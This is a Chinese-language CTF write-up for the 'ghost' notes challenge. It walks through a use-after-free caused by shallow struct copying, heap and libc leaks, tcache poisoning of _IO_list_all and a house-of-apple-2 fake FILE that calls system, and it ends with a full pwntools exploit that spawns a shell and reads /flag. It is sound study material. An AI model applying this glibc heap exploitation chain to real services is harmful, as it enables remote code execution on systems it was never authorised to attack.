# ghost 题解

复制槽位 0 到 1，再删掉 1，槽位 0 仍能读到内容。两个槽位共用同一块堆数据，删除副本时只清了副本自己的结构体。

```
$ checksec --file=ghost
    Arch:       amd64-64-little
    RELRO:      Full RELRO
    Stack:      No canary found
    NX:         NX enabled
    PIE:        PIE enabled
    RUNPATH:    b'.'
```

PIE 开着，堆和程序地址都不能照搬本地值；Full RELRO 下 GOT 也不能写。利用过程中得先从程序拿到 heap 和 libc 地址。

启动时它会报槽位和便签大小：

```
========================================
         ghost notes  v1.4
   一个会自己记事的便签本  (c) LADD
========================================

[自检] 便签结构体: 48 字节
[自检] 槽位表: 32 项, 已用 0 项
[自检] 单条上限: 512 字节
...
1 新建   2 删除   3 查看   4 编辑   5 重命名   6 复制
7 搜索   8 恢复   9 统计  10 历史  11 关于    12 退出
>
```

输入顺序如下：

```
> 1
槽位: 0
标题: hello
大小: 16
内容: hello
已保存为 #1。
> 6
源槽位: 0
目标槽位: 1
复制完成。
> 2
槽位: 1
删除完成。
（回收站里还能找到，别担心。）
> 3
槽位: 0
标题: hello
长度: 16
hello
```

删掉槽位 1 后，槽位 0 仍然指着刚释放的 chunk。这个旧指针既能读 tcache 数据，也能在后面改写它。

![checksec](images/01-checksec.png)

*图 1*

`notes` 是 32 项、每项 0x30 字节的数组：

```c
struct note {
    size_t   size;              /* 0x00 */
    char    *data;              /* 0x08 */
    char     title[24];         /* 0x10 */
    unsigned flags;             /* 0x28 */
    unsigned magic;             /* 0x2c */
};
```

`magic` 值是 `0x4753544e`，用于标记有效槽位。

Ghidra 里的复制函数只搬这些字段：

![dup](images/04-dup-ghidra.png)

*图 2：Ghidra 里复制（`FUN_0010222d`），48 字节结构体直接搬过去，没有任何 malloc*

复制时，程序把结构体字段照搬到目标槽位，其中 `data` 只是一个指针，没有复制它指向的内容。于是两个槽位共用同一块堆内存。

删除时会释放数据，再清理当前槽位：

```c
free(notes[i].data);
mark_freed(notes[i].data);      /* 防重复删除用的表 */
memset(&notes[i], 0, sizeof(notes[i]));
```

`show` 和 `edit` 不会检查另一个槽位是否还指向这块内存，仍照常读写。

![show](images/05-show-ghidra.png)

*图 3：Ghidra 里查看（`FUN_00101f85`），`write` 的第三个参数是 size*

`show` 用 `write(1, data, size)` 输出内容，不会在 `\x00` 停下；释放后的 `fd` 也能完整读出来。

释放后，chunk 开头变成 tcache 的 `fd`，并按 safe-linking 编码：

```
fd = next ^ (chunk 地址 >> 12)
```

单独释放 chunk0 时，链表为空，读到的就是 `chunk0 >> 12`。再释放相邻的 chunk1，它的 `fd` 是：

```
chunk1->fd = chunk0 ^ (chunk1 >> 12)
```

这次分配中，两块 chunk 分别在 `heap+0x2a0` 和 `heap+0x2d0`，同处一页。将第二个输出与第一个输出异或即可还原 chunk0，再加 `0x30` 得到 chunk1：

```python
mangled = u64(show(0, 0x20)[:8])
u0 = u64(show(1, 0x20)[:8]) ^ mangled
u1 = u0 + 0x30
```

每次 `del` 都会清掉被删槽位，所以先复制到临时槽位，再删临时槽位，原槽位才能保留悬空指针：

```python
add(0, 0x20, b"A" * 0x20, b"a")
add(1, 0x20, b"B" * 0x20, b"b")

dup(0, 2)
dele(2)          # 副本释放，槽位 0 还指着
dup(1, 3)
dele(3)
```

要拿 libc 地址，我把同一 size 的 chunk 分配 8 个，再留一个 guard。tcache 装满 7 个后，第 8 个释放进 unsorted bin：

```python
for i in range(7, 15):
    add(i, 0x100, b"C" * 0x100)
add(15, 0x100, b"guard")

for i in range(7, 14):
    dup(i, 20)
    dele(20)      # 前 7 个塞满 tcache

dup(14, 20)
dele(20)          # 第 8 个进 unsorted bin
```

先把 chunk 全部分配完再释放。若边分配边释放，后续 `malloc` 会复用 tcache 里的 chunk，第 8 个就不会按预期进入 unsorted bin。

头 16 字节是 `[fd][bk]`，都指向 `main_arena + 0x60`：

```python
libc_base = u64(show(14, 0x100)[:8]) - 0x21ace0
```

`0x21ace0` 是附件这份 libc 的偏移，用 gdb 查看 `main_arena` 可以确认。

![leak](images/02-leak.png)

*图 4*

拿到 libc 基址后，我把 tcache 链改到 `_IO_list_all`，让程序退出时处理伪造的 `FILE`。

退出时，`_IO_cleanup` 会遍历 `_IO_list_all`。伪造的 `FILE` 满足下面的检查后会进入 `_IO_OVERFLOW`：

```c
if (fp->_mode <= 0 && fp->_IO_write_ptr > fp->_IO_write_base)
    _IO_OVERFLOW(fp, EOF);
```

把 vtable 指向 `_IO_wfile_jumps`，并将 `_wide_data->_IO_write_base` 设为 0，退出流程就会继续走到 `_IO_wdoallocbuf`。我在 gdb 里追到最后的间接调用：

```
pwndbg> disassemble _IO_wdoallocbuf
Dump of assembler code for function _IO_wdoallocbuf:
   0x0000000000083b34 <+4>:	mov    rax,QWORD PTR [rdi+0xa0]
   ...
   0x0000000000083b54 <+36>:	mov    rax,QWORD PTR [rax+0xe0]
   0x0000000000083b5b <+43>:	call   QWORD PTR [rax+0x68]
```

`0xa0` 取出 `_wide_data`，`0xe0` 取出宽字符 vtable，调用目标在偏移 `0x68`。我把这个位置填成 `system`；调用时 `rdi` 还是 `FILE *`，所以把 `_flags` 开头布置成 `"  sh;"`，就能让它执行 shell 命令。

伪造结构里需要填的 `_IO_FILE` 字段：

| 偏移 | 字段 |
| --- | --- |
| 0x00 | `_flags` |
| 0x20 | `_IO_write_base` |
| 0x28 | `_IO_write_ptr` |
| 0x68 | `_chain` |
| 0xa0 | `_wide_data` |
| 0xc0 | `_mode` |
| 0xd8 | `vtable` |

`_IO_wide_data` 里要用 `0x18`（`_IO_write_base`）、`0x30`（`_IO_buf_base`）、`0xe0`（`_wide_vtable`），假 vtable 的 `0x68` 放 `system`。

`fake_file`、`fake_wide` 和假 vtable 分别放在三块预先分配的 chunk 里。先占好位置，拿到 libc 基址后再用 `edit` 写入：

```python
fake_file = u0 + 0x60      # 0xF0 的 chunk
fake_wide = u0 + 0x150     # 0x100 的 chunk
fake_vt   = u0 + 0x250     # 0x90 的 chunk

add(4, 0xE0, b"F" * 0xE0)
add(5, 0xF8, b"W" * 0xF8)
add(6, 0x80, b"V" * 0x80)
```

这三块必须在 unsorted bin 泄漏前分配。否则 `malloc(0xE0)` 可能从刚释放的 `0x110` chunk 切空间，前面算好的地址就变了。

`tcache[0x30]` 里还剩 chunk1 和 chunk0 两项。把 chunk1 的 `fd` 改成 `_IO_list_all` 后，先分配一次取出 chunk1，下一次分配就会写到 `_IO_list_all`：

```python
edit(1, p64(io_list_all ^ (u1 >> 12)))
add(24, 0x20, b"X" * 0x20)                  # 先弹掉 chunk1
add(25, 0x20, p64(fake_file) + p64(0) * 3)  # 落到 _IO_list_all
```

`_IO_list_all` 是 16 字节对齐的，tcache 的 `aligned_OK` 检查能过。第二次 `add` 的 `read` 直接写在 `_IO_list_all` 上，后面 0x18 字节原本就是 0，一起写 0 不影响。

菜单选 12 退出，触发前面这段清理流程。

完整 exp：

```python
#!/usr/bin/env python3
import sys
import time

from pwn import *

context.arch = 'amd64'
libc = ELF('./libc.so.6', checksec=False)
p = remote(sys.argv[1], int(sys.argv[2])) if args.REMOTE else process('./ghost')


def menu():
    p.recvuntil(b'> ')


def add(i, size, data, title=b'n'):
    p.sendline(b'1')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    p.recvuntil('标题: '.encode())
    p.sendline(title)
    p.recvuntil('大小: '.encode())
    p.sendline(str(size).encode())
    p.recvuntil('内容: '.encode())
    p.send(data)
    menu()


def dele(i):
    p.sendline(b'2')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    menu()


def show(i, n):
    p.sendline(b'3')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    p.recvuntil('长度: '.encode())
    p.recvline()
    data = p.recvn(n)
    p.recvline()
    menu()
    return data


def edit(i, data):
    p.sendline(b'4')
    time.sleep(0.05)
    p.sendline(str(i).encode())
    time.sleep(0.05)
    p.send(data)
    menu()


def dup(a, b):
    p.sendline(b'6')
    time.sleep(0.05)
    p.sendline(str(a).encode())
    p.recvuntil('目标槽位: '.encode())
    p.sendline(str(b).encode())
    menu()


p.recvuntil(b'LADD')
menu()

# 复制一份、删掉副本，原槽位留下野指针
add(0, 0x20, b'A' * 0x20, b'a')
add(1, 0x20, b'B' * 0x20, b'b')
dup(0, 2)
dele(2)
dup(1, 3)
dele(3)

mangled = u64(show(0, 0x20)[:8])
u0 = u64(show(1, 0x20)[:8]) ^ mangled
u1 = u0 + 0x30

# 伪造结构用的三块堆，地址先占好
fake_file, fake_wide, fake_vt = u0 + 0x60, u0 + 0x150, u0 + 0x250
add(4, 0xE0, b'F' * 0xE0)
add(5, 0xF8, b'W' * 0xF8)
add(6, 0x80, b'V' * 0x80)

# 8 个 0x110，前 7 个塞满 tcache，第 8 个进 unsorted bin
for i in range(7, 15):
    add(i, 0x100, b'C' * 0x100)
add(15, 0x100, b'guard')
for i in range(7, 14):
    dup(i, 20)
    dele(20)
dup(14, 20)
dele(20)
libc.address = u64(show(14, 0x100)[:8]) - 0x21ACE0

# house of apple 2：假 FILE + 假 wide_data + 假 vtable
f = bytearray(0xE0)
f[0x00:0x08] = b'  sh;\x00\x00\x00'
f[0x28:0x30] = p64(1)
f[0xA0:0xA8] = p64(fake_wide)
f[0xD8:0xE0] = p64(libc.sym['_IO_wfile_jumps'])

w = bytearray(0xF8)
w[0x20:0x28] = p64(1)
w[0xE0:0xE8] = p64(fake_vt)

v = bytearray(0x80)
v[0x68:0x70] = p64(libc.sym['system'])

edit(4, bytes(f))
edit(5, bytes(w))
edit(6, bytes(v))

# tcache poisoning，把 _IO_list_all 换成假 FILE
edit(1, p64(libc.sym['_IO_list_all'] ^ (u1 >> 12)))
add(24, 0x20, b'X' * 0x20)
add(25, 0x20, p64(fake_file) + p64(0) * 3)

p.sendline(b'12')
time.sleep(0.3)
p.sendline(b'cat /flag')
time.sleep(0.5)
print(p.recvrepeat(2).decode(errors='replace'), end='')
```

跑一下：

```
$ cd source && python3 ../writeup/solve.py
[+] chunk0 = 0xd7c1b2d3f2a0  chunk1 = 0xd7c1b2d3f2d0
[+] libc_base = 0x7c2d4e6a5000
[+] _IO_list_all -> fake FILE
flag{local_test_flag}
```

![getshell](images/03-getshell.png)

*图 5*
